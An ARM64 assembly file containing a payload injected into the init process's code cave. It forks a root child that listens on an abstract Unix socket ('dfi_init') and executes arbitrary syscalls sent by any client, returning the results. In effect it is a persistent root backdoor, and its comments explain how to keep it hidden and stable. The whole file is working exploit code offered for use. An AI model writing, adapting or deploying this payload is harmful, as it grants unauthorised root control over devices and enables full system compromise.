/*
 * payload_relay.S — dfi_init relay payload (clean-room, from the spec only)
 *
 * Reached by a branch from a patched site in init's address space. The
 * framework half has already checked tid==1 then uid==0, taken the
 * once-per-boot mutex and forked. The parent is already back in init's
 * event loop; the child falls through to the code below and never returns.
 * Everything that can block therefore happens only in the child.
 */

    .arch armv8-a
    .include "include.inc"

/* Single section on purpose: the injector copies one contiguous blob into
 * a code cave, so code and constants must be laid out together and every
 * constant is addressed PC-relatively (adr), never through a relocation. */
    .data

    .global relay_data
relay_data:

    .global frame_mutex_file
frame_mutex_file:
.Lmutex_path:                   /* local alias: adr to a global would leave a
                                 * relocation in the blob, a local one folds */
    .asciz  "/dev/.dfr"

    .balign 4
    .global relay_arg_off
relay_arg_off:
    .word   0                   /* this payload takes no argument */

/* sockaddr_un for the abstract name "dfi_init": family(2) + leading
 * NUL(1) + name(8) = 11. The leading NUL is what makes the address
 * abstract; drop it and bind() silently looks for a file named "dfi_init". */
relay_addr:
    .hword  AF_UNIX
    .byte   0
    .ascii  "dfi_init"
    .equ    relay_addr_len, 11

    .global relay_ready_file
relay_ready_file:
.Lready_path:
    .asciz  "/dev/.dfr.rd"

    .balign 4
    .global relay_start
relay_start:
    .include "frame_head.inc"

    /* Child. New session first so a client hang-up cannot signal us. */
    mov     x8, SYS_setsid
    svc     0
    tbnz    w0, #31, 9f

    /* One working page for the whole service, mapped here and inherited
     * by every connection child. Carving it off the stack instead would
     * put it below init's already-deep stack pointer, straight into the
     * guard page: the handler dies on the first byte it touches. */
    mov     x0, xzr
    mov     x1, #4096
    mov     x2, #(PROT_READ|PROT_WRITE)
    mov     x3, #(MAP_PRIVATE|0x20)      /* | MAP_ANONYMOUS */
    movn    x4, #0                       /* fd = -1 */
    mov     x5, xzr
    mov     x8, SYS_mmap
    svc     0
    tbnz    x0, #63, 9f
    mov     x21, x0                      /* x21 = request/response page */

    mov     x0, #AF_UNIX
    mov     x1, #SOCK_STREAM
    mov     x2, xzr
    mov     x8, SYS_socket
    svc     0
    tbnz    w0, #31, 9f
    mov     x19, x0                      /* x19 = listener */

    mov     x0, x19
    adr     x1, relay_addr
    mov     x2, #relay_addr_len
    mov     x8, SYS_bind
    svc     0
    tbnz    w0, #31, 9f

    mov     x0, x19
    mov     x1, #8
    mov     x8, SYS_listen
    svc     0
    tbnz    w0, #31, 9f

    /* Publish readiness only now: the injector unhooks as soon as this
     * file exists, so an earlier marker would let it pull the cave out
     * from under code that is still running. */
    adr     x1, .Lready_path
    mov     x0, -100
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0

1:  mov     x0, x19
    mov     x1, xzr
    mov     x2, xzr
    mov     x8, SYS_accept
    svc     0
    tbnz    w0, #31, 1b                 /* EINTR/ECONNABORTED are routine:
                                         * retry, never tear the service down */
    mov     x20, x0

    /* Plain fork-like clone: SIGCHLD only. Any flag that makes the kernel
     * write a tid into user memory would write into a stack slot that is
     * long gone by the time the child exits. */
    mov     x0, SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, SYS_clone
    svc     0

    cbnz    x0, 2f
    mov     x0, x19                      /* handler: the listener is not ours */
    mov     x8, SYS_close
    svc     0
    b       3f

2:  mov     x0, x20                      /* parent: drop the connection and
                                          * go back to accepting */
    mov     x8, SYS_close
    svc     0
    b       1b

3:  mov     x22, xzr                      /* bytes of this request so far */
4:  mov     x0, x20
    add     x1, x21, x22
    mov     x2, #4096
    sub     x2, x2, x22
    mov     x8, SYS_read
    svc     0
    cmp     x0, #0
    b.le    8f                            /* EOF or error: peer is gone */
    add     x22, x22, x0
    cmp     x22, #4096
    b.lt    4b                            /* a stream is not a page: keep
                                           * reading until the page is full */

    ldr     w9, [x21, #56]
    tbnz    w9, #7, 8f                    /* terminate: no dispatch, no reply */

    /* Turn the flagged arguments from data-area offsets into pointers. */
    add     x23, x21, #64                 /* data area base */
    mov     x24, #1
    add     x10, x21, #8                  /* &arg[0] */
    mov     x11, #5                        /* bits 0..4, one per argument */
5:  tst     w9, w24
    b.eq    6f
    ldr     x12, [x10]
    add     x12, x12, x23
    str     x12, [x10]
6:  add     x10, x10, #8
    lsl     x24, x24, #1
    subs    x11, x11, #1
    b.ne    5b

    ldr     x8, [x21]                      /* call number, then the six args */
    ldp     x0, x1, [x21, #8]
    ldp     x2, x3, [x21, #24]
    ldp     x4, x5, [x21, #40]
    svc     0

    str     x0, [x21]                      /* return value at offset 0 */
    mov     w9, #0xD1
    strb    w9, [x21, #60]                 /* status byte: resync marker */

    mov     x22, xzr
7:  mov     x0, x20
    add     x1, x21, x22
    mov     x2, #4096
    sub     x2, x2, x22
    mov     x8, SYS_write
    svc     0
    cmp     x0, #0
    b.le    8f
    add     x22, x22, x0
    cmp     x22, #4096
    b.lt    7b
    b       3b                            /* next request on this connection */

8:  mov     x0, x20
    mov     x8, SYS_close
    svc     0
9:  mov     x0, xzr
    mov     x8, SYS_exit
    svc     0
    b       9b

    .include "frame_tail.inc"

    .global relay_end
relay_end:
    .global relay_len
relay_len:
    .word   relay_end - relay_data
